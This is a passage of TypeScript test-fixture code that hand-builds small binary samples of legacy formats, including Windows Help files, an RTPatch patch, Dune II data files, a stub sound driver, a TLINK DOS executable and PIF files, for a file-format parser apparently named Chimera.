    ...[1, 24, 3, ...u16(1), 0, 0x80, 0, 1, 1, 0],
];

/** A picture of a help file: 1-bit, 8 × 2, its rows packed in runs, with these hotspots. */
function helpPicture(signature: number, hotspots: number[]): number[] {
    // Rows of 4 bytes (8 pixels, padded), the bottom one first: F0 00 00 00 and 0F 00 00 00, each a byte as it is, then 3 zeros.
    const pixels = [0x81, 0xf0, 0x03, 0x00, 0x81, 0x0f, 0x03, 0x00];
    const head = [
        6,
        1,
        ...helpLong(96),
        ...helpLong(96),
        ...helpWord(1),
        ...helpWord(1),
        ...helpLong(8),
        ...helpLong(2),
        ...helpLong(2),
        ...helpLong(0),
        ...helpLong(pixels.length),
        ...helpLong(hotspots.length),
    ];
    const pictureAt = 8;
    const dataAt = head.length + 8 + 8;
    return [...u16(signature), ...u16(1), ...u32(pictureAt), ...head, ...u32(dataAt), ...u32(hotspots.length ? dataAt + pixels.length : 0), ...[0, 0, 0, 0, 255, 255, 255, 0], ...pixels, ...hotspots];
}

/**
 * A help picture on its own (SHG): a metafile, not packed, stretched to fit 76.2 × 50.8 mm, whose sun is a hotspot that
 * opens a topic in a popup. Made by hand after helpdeco's helpfile.txt.
 */
export function helpDrawing(): Uint8Array {
    const metafile = Array.from(wmfPicture().subarray(22));
    const hotspots = [1, ...u16(1), ...u32(0), 0xe2, 0, 0, ...u16(5715), ...u16(423), ...u16(1270), ...u16(1270), ...u32(0x370e6d04), ...helpString('sun'), ...helpString('second')];
    const head = [8, 0, ...helpWord(8), ...u16(7620), ...u16(5080), ...helpLong(metafile.length), ...helpLong(metafile.length), ...helpLong(hotspots.length)];
    const dataAt = head.length + 8;
    return Uint8Array.from([...u16(0x506c), ...u16(1), ...u32(8), ...head, ...u32(dataAt), ...u32(dataAt + metafile.length), ...metafile, ...hotspots]);
}

/** A help file of these internal files. */
export function helpFile(files: [string, number[]][]): Uint8Array {
    // Laid out from byte 16: each file's 9-byte header and its bytes, then the directory.
    const out: number[] = [];
    const where: [string, number][] = [];
    for (const [name, bytes] of files) {
        where.push([name, 16 + out.length]);
        out.push(...u32(9 + bytes.length), ...u32(bytes.length), 4, ...bytes);
    }
    const directoryAt = 16 + out.length;
    const directory = helpBtree(
        'z4',
        where.sort(([x], [y]) => (x < y ? -1 : 1)).map(([name, at]) => [...helpString(name), ...u32(at)]),
        true
    );
    out.push(...u32(9 + directory.length), ...u32(directory.length), 4, ...directory);
    return bytes([...u32(0x00035f3f), ...u32(directoryAt), ...u32(0xffffffff), ...u32(16 + out.length)], out);
}

/**
 * A Windows Help file, made small: two topics, the first with a font change (to bold green Arial, from |FONT), a tab, a
 * line break, a jump (to the second) and a picture, the second with a table of two cells, all of it non-scrolling. Its phrase table shortens the text, as Windows 3.1's
 * help compiler does (|Phrases, the file version 21), or with `hall` as Windows 95's does (|PhrIndex and |PhrImage,
 * version 33). |SYSTEM gives a title, a copyright, the contents topic, a macro and a window; there are title, context,
 * keyword and map indexes, and |bm0, a 1-bit picture packed in runs, with a hotspot that jumps to the second topic.
 * The topics are LZ77-packed (every byte as it is), in one 4 KB block. Made by hand after helpdeco's helpfile.txt.
 */
export function winHelp({ hall = false, picture: shown }: { hall?: boolean; picture?: number[] } = {}): Uint8Array {
    const [ansi, zstr] = [helpText, helpString];
    const phrases = ['Chimera', 'sample', 'the '];

    // A topic record (TOPICLINK): its size, its text's size unpacked, the records before and after, its first part's size, its kind.
    type Link = { type: number; first: number[]; strings: string[] };
    /** The strings, with the phrases put in: Windows 3.1's codes (1 to 15 and a byte) or Hall's. */
    const shorten = (s: number[]): number[] => {
        const out: number[] = [];
        const literal: number[] = [];
        const flush = () => {
            // Hall: runs of up to 32 bytes as they are, after (length - 1) × 8 + 3.
            for (let i = 0; i < literal.length; i += 32) {
                const part = literal.slice(i, i + 32);
                out.push(((part.length - 1) << 3) | 3, ...part);
            }
            literal.length = 0;
        };
        for (let i = 0; i < s.length;) {
            const n = phrases.findIndex((ph) => ansi(ph).every((v, k) => s[i + k] === v));
            if (n < 0) {
                if (hall) literal.push(s[i]);
                else out.push(s[i]);
                i++;
                continue;
            }
            i += phrases[n].length;
            if (hall) {
                flush();
                out.push(n * 2);
            } else {
                // A space after it, when there is one, goes in the code's low bit.
                const space = s[i] === 0x20 && !phrases[n].endsWith(' ');
                if (space) i++;
                const v = n * 2 + (space ? 1 : 0);
                out.push((v >> 8) + 1, v & 0xff);
            }
        }
        flush();
        return out;
    };
    const topicOffsets: number[] = [];
    const links: Link[] = [];
    // The first topic: its header, then its text.
    const textStrings = ['Chimera’s sample help, ', 'in bold.', 'Name', 'Value', 'See ', 'the second topic', '.', '', ''];
    const charsOf = (strings: string[]) => strings.reduce((n, s) => n + ansi(s).length + 1, 0);
    const firstChars = charsOf(textStrings);
    // Its codes: a font, the end of a paragraph, a tab, a line break, a jump (to the second topic: the hash of its context
    // name, as |CONTEXT has it), its end, the end of a paragraph, a picture (bm0, with 1 hotspot), and the end.
    const paragraph = [0, 0x80, ...u16(0), ...u16(0x0002), ...helpWord(0x40 + 5)];
    const picture = [0x86, 0x22, ...helpSignedLong(4), ...helpWord(1), ...u16(0), ...u16(0)];
    // The hashes of the topics' context names, "welcome" and "second", as WinHelp makes them (helpfile.txt).
    const WELCOME = 0x2454ab76;
    const SECOND = 0x370e6d04;
    const codes1 = [0x80, ...u16(1), 0x82, 0x83, 0x81, 0xe3, ...u32(SECOND), 0x89, 0x82, ...picture, 0xff];
    const tableStrings = ['Left', '', 'Right', '', ''];
    const tableChars = charsOf(tableStrings);
    // A table of 2 columns, of fixed width: each 2 inches wide (288 half points), the first's gap (its left margin) 0, the
    // second's 5.5 points, as real ones are (helpfile.txt puts the gap first; real files, and helpdeco, the width). Each
    // cell's paragraph its column, then the end of its paragraph and the end.
    const cell = (column: number) => [...u16(column), ...u16(0), 0, 0, 0x80, ...u16(0), ...u16(0)];
    const table = [2, 1, ...u16(288), ...u16(0), ...u16(288), ...u16(11), ...cell(0), 0x82, 0xff, ...cell(1), 0x82, 0xff, ...u16(0xffff)];
    topicOffsets.push(0, firstChars);
    links.push({ type: 2, first: [], strings: ['Welcome', 'Chimera()'] });
    links.push({ type: 0x20, first: [...helpSignedLong(0), ...helpWord(firstChars), ...paragraph, ...codes1], strings: textStrings });
    links.push({ type: 2, first: [], strings: ['Second topic'] });
    links.push({ type: 0x23, first: [...helpSignedLong(0), ...helpWord(tableChars), ...table], strings: tableStrings });
    // The records, laid out from TOPICPOS 12; a topic header's first part is its TOPICHEADER.
    const stream: number[] = [];
    const sizes = links.map((l) => {
        const raw = l.strings.flatMap((s) => [...ansi(s), 0]);
        // Stored as it is when shortening wouldn't make it shorter, as the compilers do (its size then says it isn't shortened).
        const short = l.type === 2 ? raw : shorten(raw);
        const packed = short.length < raw.length ? short : raw;
        const first = l.type === 2 ? 28 : l.first.length;
        return { raw, packed, first: 21 + first };
    });
    const positions: number[] = [];
    let at = 12;
    for (const s of sizes) {
        positions.push(at);
        at += s.first + s.packed.length;
    }
    const endAt = at;
    links.forEach((l, i) => {
        const s = sizes[i];
        const next = positions[i + 1] ?? endAt;
        // The second topic is all non-scrolling: its band starts at its table, and the scrolling part is -1.
        const band = i === 2 ? [...u32(positions[3]), ...u32(0xffffffff)] : [...u32(0xffffffff), ...u32(positions[i])];
        const first = l.type === 2 ? [...u32(0), ...u32(0xffffffff), ...u32(0xffffffff), ...u32(i >> 1), ...band, ...u32(positions[i + 2] ?? endAt)] : l.first;
        stream.push(...u32(s.first + s.packed.length), ...u32(s.raw.length), ...u32(positions[i - 1] ?? 0xffffffff), ...u32(next), ...u32(s.first), l.type, ...first, ...s.packed);
    });
    // The last record: it only ends the chain.
    stream.push(...u32(21), ...u32(0), ...u32(positions.at(-1)!), ...u32(0xffffffff), ...u32(21), 2);
    const topic = [...u32(0xffffffff), ...u32(12), ...u32(positions[2]), ...helpLz77(stream)];
    const endOffset = firstChars + tableChars;

    // The phrases.
    const phraseBytes = phrases.flatMap(ansi);
    let phraseFiles: [string, number[]][];
    if (!hall) {
        const offsets: number[] = [];
        let o = 2 * (phrases.length + 1);
        for (const p of phrases) {
            offsets.push(o);
            o += p.length;
        }
        offsets.push(o);
        phraseFiles = [['|Phrases', [...u16(phrases.length), ...u16(0x0100), ...u32(phraseBytes.length), ...offsets.flatMap(u16), ...helpLz77(phraseBytes)]]];
    } else {
        // Each length: as many 1s as it has 4s past the first, a 0, then 2 bits of what's left; the bits from the lowest up.
        const bits: number[] = [];
        for (const p of phrases) {
            const n = p.length - 1;
            for (let k = 0; k < n >> 2; k++) bits.push(1);
            bits.push(0, n & 1, (n >> 1) & 1);
        }
        const words: number[] = [];
        for (let i = 0; i < bits.length; i += 32) words.push(bits.slice(i, i + 32).reduce((w, v, k) => w | (v << k), 0) >>> 0);
        const index = [...u32(1), ...u32(phrases.length), ...u32(0), ...u32(phraseBytes.length), ...u32(phraseBytes.length), ...u32(0), ...u16(2), ...u16(0x4a00), ...words.flatMap(u32), ...u32(0)];
        phraseFiles = [
            ['|PhrIndex', index],
            ['|PhrImage', phraseBytes],
        ];
    }

    // |SYSTEM: its header (1997-01-01), then its records.
    const record = (type: number, data: number[]) => [...u16(type), ...u16(data.length), ...data];
    const window = [
        ...u16(0x7f),
        ...helpFixed('main', 10),
        ...helpFixed('main', 9),
        ...helpFixed('Chimera Help', 51),
        ...u16(100),
        ...u16(100),
        ...u16(600),
        ...u16(800),
        ...u16(0),
        ...u32(0xffffff),
        ...u32(0xc0c0c0),
    ];
    const system = [
        ...u16(0x036c),
        ...u16(hall ? 33 : 21),
        ...u16(1),
        ...u32(852076800),
        ...u16(4),
        ...record(1, zstr('Chimera Sample Help')),
        ...record(2, zstr('Chimera, 1997')),
        ...record(3, u32(0)),
        ...record(4, zstr('BrowseButtons()')),
        ...record(6, window),
    ];
    // |bm0, with a hotspot (a jump to "second") over all of it.
    const bm0 = shown ?? helpPicture(0x506c, [1, ...u16(1), ...u32(0), 0xe3, 0, 0, ...u16(0), ...u16(0), ...u16(8), ...u16(2), ...u32(SECOND), ...zstr('arrow'), ...zstr('second')]);
    const files: [string, number[]][] = [
        ['|SYSTEM', system],
        ...phraseFiles,
        ['|TOPIC', topic],
        [
            '|TTLBTREE',
            helpBtree('Lz', [
                [...u32(0), ...zstr('Welcome')],
                [...u32(topicOffsets[1]), ...zstr('Second topic')],
                [...u32(endOffset), 0],
            ]),
        ],
        [
            '|CONTEXT',
            helpBtree('L4', [
                [...u32(WELCOME), ...u32(0)],
                [...u32(SECOND), ...u32(topicOffsets[1])],
            ]),
        ],
        [
            '|KWBTREE',
            helpBtree('F24', [
                [...zstr('chimera'), ...u16(2), ...u32(0)],
                [...zstr('table'), ...u16(1), ...u32(8)],
            ]),
        ],
        ['|KWDATA', [...u32(0), ...u32(topicOffsets[1]), ...u32(topicOffsets[1])]],
        ['|CTXOMAP', [...u16(1), ...u32(100), ...u32(0)]],
        ['|bm0', bm0],
        ['|FONT', HELP_FONTS],
    ];
    return helpFile(files);
}

/**
 * A Windows 3.0 Help file, made small: two topics, the first with a font change, a popup and a jump to the second, by its
 * number, and a picture. Nothing's packed, but one phrase is taken out of the text. Its topics are in blocks of 2 KB,
 * each record saying how far it is to the next; |TOMAP says where each topic is, and the indexes lead to those places.
 * Laid out by hand as helpdeco's helpfile.txt and the real files it was checked against have it.
 */
export function winHelp30(): Uint8Array {
    const [ansi, zstr] = [helpText, helpString];
    const phrase = 'Chimera';
    // Phrase 0 as its two-byte code, 1 and 0; 1 and 1 when there's a space after it.
    const shorten = (s: string) => {
        const at = s.indexOf(phrase);
        if (at < 0) return ansi(s);
        const space = s[at + phrase.length] === ' ';
        return [...ansi(s.slice(0, at)), 1, space ? 1 : 0, ...ansi(s.slice(at + phrase.length + (space ? 1 : 0)))];
    };
    const paragraph = [0, 0x80, ...u16(0), ...u16(0x0002), ...helpWord(0x40 + 5)];
    /** A paragraph's record: its layout, a code after each string. */
    const words = (strings: string[], codes: number[]) => ({
        type: 1,
        first: [...helpSignedLong(paragraph.length + codes.length), ...paragraph, ...codes],
        raw: strings.flatMap(zstr),
        packed: strings.flatMap((s) => [...shorten(s), 0]),
    });
    /** A topic's header: its size (nothing reads it), and the topics before and after it in the browse sequence. */
    const topic = (title: string, before: number, after: number) => ({
        type: 2,
        first: [...u32(0), ...u32(before), ...u32(after)],
        raw: zstr(title),
        packed: zstr(title),
    });
    const popup = [0xe0, ...u32(17)];
    const jump = [0xe1, ...u32(17)];
    const picture = [0x86, 3, ...helpSignedLong(4), ...u16(0), ...u16(0)];
    const records = [
        topic('Welcome', 0xffff, 17),
        words(['Chimera sample help, ', 'in bold.', 'See ', 'this', ' or ', 'the second topic', '.', '', ''], [0x80, ...u16(1), 0x82, ...popup, 0x89, ...jump, 0x89, 0x82, ...picture, 0xff]),
        topic('Second topic', 16, 0xffff),
        words(['The second.'], [0xff]),
        { type: 2, first: [...u32(0), ...u32(0xffff), ...u32(0xffff)], raw: [], packed: [] },
    ];
    // Block 1's header, then the records, each with its size, how far back the one before is, and how far on the next.
    const block = [...u32(0xffffffff), ...u32(12), ...u32(12)];
    const positions: number[] = [];
    let before = 0;
    for (const { type, first, raw, packed } of records) {
        const size = 21 + first.length + packed.length;
        positions.push(block.length);
        block.push(...u32(size), ...u32(raw.length), ...u32(before), ...u32(size), ...u32(21 + first.length), type, ...first, ...packed);
        before = size;
    }
    const [welcome, , second] = positions;
    // Its version, 15, and when it was made (1992-01-01), then the title.
    const system = [...u16(0x036c), ...u16(15), ...u16(1), ...u32(694224000), ...u16(0), ...zstr('Chimera 3.0 Help')];
    return helpFile([
        ['|SYSTEM', system],
        ['|Phrases', [...u16(1), ...u16(0x0100), ...u16(4), ...u16(4 + phrase.length), ...ansi(phrase)]],
        ['|TOPIC', block],
        ['|TOMAP', [...u32(welcome), ...new Array(15 * 4).fill(0), ...u32(welcome), ...u32(second)]],
        [
            '|TTLBTREE',
            helpBtree('Lz', [
                [...u32(welcome), ...zstr('Welcome')],
                [...u32(second), ...zstr('Second topic')],
            ]),
        ],
        ['|KWBTREE', helpBtree('F24', [[...zstr('chimera'), ...u16(2), ...u32(0)]])],
        ['|KWDATA', [...u32(welcome), ...u32(second)]],
        ['|KWMAP', [...u16(1), ...u32(0), ...u16(0)]],
        ['|CTXOMAP', [...u16(1), ...u32(100), ...u32(second)]],
        ['bm0', helpPicture(0x706c, [])],
        ['|FONT', HELP_FONTS],
    ]);
}

/** RTPatch's checksum: each byte XORed in, then the whole rotated left by 8, within `bits` bits. As rtptool's SPEC.md has it. */
function rtSum(data: ArrayLike<number>, bits: number): number {
    const mask = (1n << BigInt(bits)) - 1n;
    let w = 0n;
    for (let i = 0; i < data.length; i++) {
        const x = (w ^ BigInt(data[i])) & mask;
        w = ((x << 8n) | (x >> BigInt(bits - 8))) & mask;
    }
    return Number(w);
}

/** The file the RTPatch sample changes: a line of text, then a long (1,000), a short (300) and a byte (7). */
export function rtPatchOld(): Uint8Array {
    return bytes(text('Red Alert 1996: v1.00 by Westwood\r\n'), u32(1000), u16(300), [7]);
}

/**
 * An RTPatch patch, made small, laid out as Counterstrike's (format 0x012C, everything stored as it is): it adds
 * NEWFILE.TXT, deletes OLDFILE.TXT, and changes PATCHME.DAT (rtPatchOld) with a program that uses every operation:
 * copies, with a gap for new bytes before them and through a stored template; zero fills and fills of 1, 2 and 4 bytes,
 * with and without a gap; the new bytes poured into the gaps; and numbers of 1, 2 and 4 bytes changed in place. Its
 * numbers take 1, 2 and 3 bytes. Made by hand after rtptool's SPEC.md.
 */
export function rtPatch(): Uint8Array {
    const date = [...u16((17 << 9) | (3 << 5) | 17), ...u16((16 << 11) | (46 << 5) | 22)];
    const entry = (name: string, attributes: number, data: ArrayLike<number>) => [
        ...text(name),
        ...new Array(14 - name.length).fill(0),
        ...u16(attributes),
        ...u32(data.length),
        ...date,
        data.length % 31,
        data.length % 30,
        ...u32(rtSum(data, 31)),
        ...u32(rtSum(data, 30)),
    ];
    const added = text('Added by the patch.\r\n');
    const deleted = text('Notes the patch deletes.\r\n');
    const old = rtPatchOld();
    const made = rtPatchNew();
    const program = [
        ...[0x02, 0x00],
        ...[0x08, 0x00, 0x09], // template 0: "Red Alert"
        ...[0x03, 0x00, 0x0a], // "Red Alert "
        ...[0x04, 0x04, 0x0e, 0x05], // a gap for "1997", then ": v1."
        ...[0x04, 0x02, 0x15, 0x0e], // a gap for "10", then " by Westwood" and its line end
        ...[0x03, 0x40, 0x23, 0x07], // the numbers, from 35 (a 2-byte number)
        ...[0x09, 0x00], // template 0 again
        ...[0x0b, 0x03], // 3 zeros
        ...[0x11, 0x2d, 0x03], // "---"
        ...[0x12, 0x61, 0x62, 0x04], // "abab"
        ...[0x13, 0x57, 0x58, 0x59, 0x5a, 0x06], // "WXYZWX"
        ...[0x0a, 0x01, 0x00], // a gap for "!", then template 0
        ...[0x14, 0x02, 0x3d, 0x03], // a gap for the line end, then "==="
        ...[0x0c, 0x01, 0x02], // a gap for "#", then 2 zeros
        ...[0x16, 0x01, 0x31, 0x32, 0x33, 0x34, 0x04], // a gap for "+", then "1234"
        ...[0x15, 0x01, 0x78, 0x79, 0x02], // a gap for "*", then "xy"
        ...[0x05, ...text('1997'), ...text('10'), ...text('!'), 0x0d, 0x0a, ...text('#'), ...text('+'), ...text('*'), ...text('END')], // the last gap runs to the end
        ...[0x10, ...u32(24), 0x01, 0x60, 0x23, 0x00], // the long at 35 (a 3-byte number), 1,000 to 1,024
        ...[0x0f, ...u16(0xffff), 0x01, 0x27], // the short at 39, 300 to 299
        ...[0x06, 0x02, 0x01], // 2 on from there, the byte at 41: 7 to 8
        ...[0x0d, 0x02, 0x00, 0x20, 0x04, 0x20], // "R" and "A" at 0 and 4 to lower case
        ...[0x07, 0x01, 0x02, 0x36, 0x01], // the dashes at 54 and 55 to dots
        ...[0x0e, 0x02, 0x01, 0x39], // the "a" at 57 to "c"
        0x01,
    ];
    const nothing = new Array(10).fill(0);
    return bytes(
        [0x4b, 0x2a, ...u16(0x012c), ...u16(0x90e4), ...u32(0), ...u16(0x0020), ...u32(made.length), ...u32(0), ...u16(0), ...u16(0), ...u16(0), ...u32(0)],
        [...u16(0x2441), ...nothing, 0x01, ...u32(added.length), ...u32(added.length), ...entry('NEWFILE.TXT', 0x20, added), ...added],
        [...u16(0x3441), ...nothing, 0x01, ...entry('OLDFILE.TXT', 0x20, deleted)],
        [...u16(0x4441), ...nothing, ...u16(0x0009), 0x01, 0x01, ...u32(program.length), ...u32(program.length), ...entry('PATCHME.DAT', 0x20, old), ...entry('PATCHME.DAT', 0x20, made), ...program],
        u16(0x1000)
    );
}

/** What the RTPatch sample makes of PATCHME.DAT, written out by hand. */
export function rtPatchNew(): Uint8Array {
    return bytes(text('red alert 1997: v1.10 by Westwood\r\n'), u32(1024), u16(299), [8], text('Red Alert'), [0, 0, 0], text('..-cbabWXYZWX!Red Alert\r\n===#'), [0, 0], text('+1234*xyEND'));
}

/**
 * Dune II's mentat encyclopedia, made small: a heading, a briefing topic (its text is the mission's), and a topic with its
 * animation, description and text. Each topic in NAME: its length, where its text is (big-endian), its heading's number, "0"
 * for a heading or "1" for a topic, its name and a NUL, the mission it's listed from. The texts in DESC are compressed.
 */
export function mentat(): Uint8Array {
    const topics: { section: string; heading: boolean; name: string; mission: number; text: string }[] = [
        { section: '0', heading: true, name: 'Briefing', mission: 0, text: 'No file?NO Desc' },
        { section: '0', heading: false, name: 'Advice', mission: 1, text: '3*No desc' },
        { section: '1', heading: true, name: 'Structures', mission: 0, text: 'No file?NO Desc' },
        { section: '1', heading: false, name: 'Wind Trap', mission: 1, text: 'windtrap.wsa*Wind Trap\rPower Output: 100 \fThe wind trap draws water from the air, and power from the wind.' },
    ];
    // The size byte, 4 bytes of where, the heading and kind, the name, its NUL, the mission.
    const entries = topics.map((t) => 1 + 4 + 2 + t.name.length + 1 + 1);
    const nameSize = entries.reduce((n, e) => n + e, 0);
    const texts = topics.map((t) => [...dune2Compress(t.text), 0]);
    const descStart = 12 + 8 + nameSize + (nameSize & 1) + 8;
    let at = descStart;
    const name: number[] = [];
    topics.forEach((t, i) => {
        name.push(entries[i], ...be32(at), t.section.charCodeAt(0), t.heading ? 0x30 : 0x31, ...text(t.name), 0, t.mission);
        at += texts[i].length;
    });
    const desc = texts.flat();
    const chunk = (id: string, body: number[]) => [...text(id), ...be32(body.length), ...body, ...(body.length & 1 ? [0] : [])];
    const longest = Math.max(...texts.map((t) => t.length));
    const body = [...chunk('NAME', name), ...chunk('DESC', desc), ...chunk('INFO', [0, 0, 0, 0, 0, 0, 0, 0, ...be32(longest)])];
    return bytes(text('FORM'), be32(4 + body.length), text('MENT'), body);
}

/**
 * A Westwood sound driver laid out as ALFX.DRV is: two jumps (to the dispatcher, and to what the timer calls), then the
 * code: functions 0 and 1 handing back the version (1.00) and the driver's size, function 2 taking two values, function 13
 * taking three and doing nothing, the rest returning at once; an AdLib player's lookup of three music commands; the
 * table of 18 functions; the dispatcher; and the commands' table. Every routine is a bare return.
 */
export function westwoodDriver(): Uint8Array {
    const out = new Array<number>(117).fill(0);
    const put = (at: number, bytes: number[]) => out.splice(at, bytes.length, ...bytes);
    const rel = (from: number, to: number) => u16((to - from) & 0xffff);
    put(0, [0xe9, ...rel(3, 99), 0xe9, ...rel(6, 41)]);
    put(6, [0xb8, ...u16(0x100), 0xcb]);
    put(10, [0xb8, ...u16(117), 0xcb]);
    put(14, [0x0e, 0xe8, ...rel(18, 6), 0xcf]);
    put(18, [0x0e, 0xe8, ...rel(22, 10), 0xcf]);
    put(22, [0xcb]);
    put(23, [0x52, 0x50, 0x0e, 0xe8, ...rel(29, 22), 0x83, 0xc4, 0x04, 0xcf]);
    put(33, [0x51, 0x52, 0x50, 0x83, 0xc4, 0x06, 0xcf]);
    put(40, [0xcf, 0xcb]);
    put(42, [0x24, 0x7f, 0x3c, 0x02, 0x7e, 0x02, 0xb0, 0x02, 0x8a, 0xd8, 0x32, 0xff, 0xd0, 0xe3, 0x2e, 0xff, 0x97, ...u16(111), 0xc3, 0xc3]);
    const functions = Array.from({ length: 18 }, (_, i) => ({ 0: 14, 1: 18, 2: 23, 13: 33 })[i] ?? 40);
    put(63, functions.flatMap(u16));
    put(99, [0x83, 0xfb, 17, 0x77, (40 - 104) & 0xff, 0xd1, 0xe3, 0x2e, 0xff, 0xa7, ...u16(63)]);
    put(111, [62, 62, 62].flatMap(u16));
    return Uint8Array.from(out);
}

/**
 * Dune II's credits (CREDITS.ENG), as 1.07's: a title, a role with two names (the first sharing its row, after 0x05), a
 * centered line with no style byte, the small print, blank rows, and the NUL that ends them. `extra` goes before the NUL.
 */
export function duneCredits(extra = ''): Uint8Array {
    return bytes(text(`\x02CHIMERA\r\r\x03Samples By:\x05\x04Chimera\r\x04Its Tests\r\r\rAnd you\r\r\x01(c) 2026 Chimera sample, not the game's.\r\r${extra}`), [0]);
}

/**
 * A DOS program as Borland's TLINK lays one out with overlays, as Dune II's is: an 80-byte header with TLINK's mark and two
 * relocations (at 0x3E, where TLINK puts them), then a 160-byte image in segments of 16 bytes each:
 *
 * - 0x0000, code: sets DS to the data segment, calls the overlay through its stub, prints the message, and exits;
 * - 0x0002, data: the message, ending in "$" as DOS prints it;
 * - 0x0004, the overlay's stub: INT 3Fh, where the overlay's code is, and one entry point;
 * - 0x0007, data: TLINK's table of the segments, with the stack's (0x000A, in the memory DOS adds).
 *
 * After the image, the overlays: the FBOV header, then the overlay's code (loading the data segment into AX, through a
 * fixup naming segment entry 1) and its fixup. `fixup` changes the fixup's offset; the checksum is set to match.
 */
export function dosProgram({ fixup = 1 }: { fixup?: number } = {}): Uint8Array {
    const pad = (b: number[], n: number) => [...b, ...Array<number>(n - b.length).fill(0)];
    const code = pad([0xb8, ...u16(2), 0x8e, 0xd8, 0x9a, ...u16(0x20), ...u16(4), 0xb4, 0x09, 0xba, ...u16(0), 0xcd, 0x21, 0xb8, ...u16(0x4c00), 0xcd, 0x21], 32);
    const message = pad(text('Hello from Chimera.$'), 32);
    const overlay = [0xb8, ...u16(1 << 3), 0xcb];
    const stub = pad([0xcd, 0x3f, ...u16(0), ...u32(0), ...u16(overlay.length), ...u16(2), ...u16(1), ...u16(0), ...Array<number>(16).fill(0), 0xcd, 0x3f, ...u16(0), 0], 48);
    const table = pad(
        [
            [0, 22, 1],
            [2, 20, 4],
            [4, 37, 3],
            [7, 40, 4],
            [10, 0x100, 4],
        ].flatMap(([s, size, flags]) => [...u16(s), ...u16(size), ...u16(flags), ...u16(0)]),
        48
    );
    const image = [...code, ...message, ...stub, ...table];
    const headerSize = 80;
    const end = headerSize + image.length;
    const header = pad(
        [
            ...text('MZ'),
            ...u16(end % 512),
            ...u16(Math.ceil(end / 512)),
            ...u16(2),
            ...u16(headerSize / 16),
            ...u16(0x10),
            ...u16(0xffff),
            ...u16(10),
            ...u16(0x100),
            ...u16(0),
            ...u16(0),
            ...u16(0),
            ...u16(0x3e),
            ...u16(0),
            ...u16(1),
            0xfb,
            0x50,
            ...text('jr'),
            ...Array<number>(0x3e - 0x22).fill(0),
            ...u32(1),
            ...u16(8),
            ...u16(0),
        ],
        headerSize
    );
    const data = bytes(header, image, text('FBOV'), u32(overlay.length + 2), u32(headerSize + 112), u32(5), overlay, u16(fixup));
    // The checksum: what makes the file's words add up to 0xFFFF.
    let sum = 0;
    for (let i = 0; i < data.length; i += 2) sum = (sum + data[i] + (data[i + 1] ?? 0) * 256) & 0xffff;
    data.set(u16((0xffff - sum) & 0xffff), 0x12);
    return data;
}

/** Enhanced-mode settings: a window, kept running behind others, Alt+Tab left to the program, Ctrl+Alt+F5 to reach it. */
const pifEnhanced = () =>
    bytes(
        [640, 256, 100, 50, 1024, 0, 2048, 512].flatMap(u16),
        u16(0x0002 | 0x0020 | 0x1000),
        u16(0x0002),
        u16(0x001f),
        [0, 0x3f, 0x000c, 0x000f].flatMap(u16),
        new Uint8Array(10),
        text('/SAMPLE /386'.padEnd(64, '\0'))
    );

/** Windows 95's settings: an icon, 50 lines, a font, the window's place, and 16 MB for a protected-mode program. */
const pifWindows95 = () => {
    const out = new Uint8Array(0x1ac);
    out.set(text('PIFMGR.DLL'), 0x58);
    out.set([12, 2, 0, 0, 0, 0, 0, 50, 1, 0, 0, 0, 0, 50, 1, 0, 5, 25, 3, 200, 1000, 2, 10].flatMap(u16), 0xa8);
    out.set([0x040c, 0, 8, 12, 8, 12].flatMap(u16), 0xde);
    out.set(text('Terminal'), 0xea);
    out.set(text('Courier New'), 0x10a);
    out.set([3, 0, 80, 50, 640, 600, 648, 627, 22, 0, 1, 0xffff, 0xffff, 0xffff, 0xffff, 40, 30, 688, 657].flatMap(u16), 0x12c);
    out.set([16384, 1].flatMap(u16), 0x1a8);
    return out;
};

/**
 * A program information file: the 0x171-byte basic section (title, memory, program, folder, parameters, screen), then the
 * section headers, each a 16-character name, the next header's offset, and its data's offset and length: "MICROSOFT PIFEX"
 * (pointing back at the basic section), then the enhanced-mode, standard-mode and Windows 95 settings. A section given as
 * a number is that many zeros.
 */
export function pif({
    sections = [
        ['WINDOWS 386 3.0', pifEnhanced()],
        ['WINDOWS 286 3.0', bytes([512, 0].flatMap(u16), [0x01, 0x40])],
        ['WINDOWS VMM 4.0', pifWindows95()],
    ] as [string, number | Uint8Array][],
} = {}): Uint8Array {
    const basic = new Uint8Array(0x171);
    const put = (at: number, value: string, length: number, pad = 0x20) => {
        basic.fill(pad, at, at + length);
        basic.set(text(value), at);
    };
    put(0x02, 'Chimera', 30);
    basic.set([...u16(640), ...u16(256)], 0x20);
    put(0x24, 'CHIMERA.EXE', 63);
    basic[0x24 + 'CHIMERA.EXE'.length] = 0;
    basic[0x63] = 0x10; // close the window when it ends
    put(0x65, 'C:\\CHIMERA', 64, 0);
    put(0xa5, '/SAMPLE', 64, 0);
    basic.set([0, 1, 0, 0xff, 25, 80, 0, 0, 7, 0], 0xe5);
    basic[1] = basic.reduce((sum, v) => sum + v, 0) & 0xff;
    const all: [string, Uint8Array][] = [['MICROSOFT PIFEX', new Uint8Array()], ...sections.map(([name, d]): [string, Uint8Array] => [name, typeof d === 'number' ? new Uint8Array(d) : d])];
    const headers: Uint8Array[] = [];
    let at = 0x171;
    all.forEach(([name, d], i) => {
        const next = at + 22 + d.length;
        headers.push(bytes(text(name.padEnd(16, '\0')), u16(i === all.length - 1 ? 0xffff : next), u16(i ? at + 22 : 0), u16(i ? d.length : 0x171), d));
        at = next;
    });
    return bytes(basic, ...headers);
}

/**
 * A Westwood string table: a 2-byte offset for each string (the first is also the table's size), then the strings, each
 * ending in a NUL. With `compressed`, Dune II's: each common pair of letters a byte. Otherwise plain DOS text, its
 * accented letters in the PC's own character set (code page 437: 0x84 is ä, 0x82 é).
 */
export function stringTable(compressed: boolean): Uint8Array {
    const lines = compressed
        ? [
              'The Harkonnen come from the dark planet of Giedi Prime.',
              'Our ancestral home is the lush planet of Caladan, where we respect the lives and rights of all people.',
              'House Ordos was formed by a group of wealthy families, driven by a lust for credits and control.',
              'Spice is the most valuable substance in the universe: whoever controls the spice controls the universe.',
              'Build a windtrap to power your base, then a refinery to process the spice your harvesters collect.',
          ]
        : ['Build', 'Geb\x84ude ausbauen', 'Am\x82lioration'];
    const encoded = lines.map((l) => [...(compressed ? dune2Compress(l) : Array.from(l, (c) => c.charCodeAt(0))), 0]);
    let at = lines.length * 2;
    const offsets = encoded.flatMap((e) => {
        const o = u16(at);
        at += e.length;
        return o;
    });
    return bytes(offsets, encoded.flat());
}

/**
 * TD map terrain (.bin): 64 × 64 cells, row by row, two bytes each: the template, then which of its tiles (across, then
 * down). 0xFF is clear ground, as everything outside a mission's playable area is. Each template is placed whole, as the
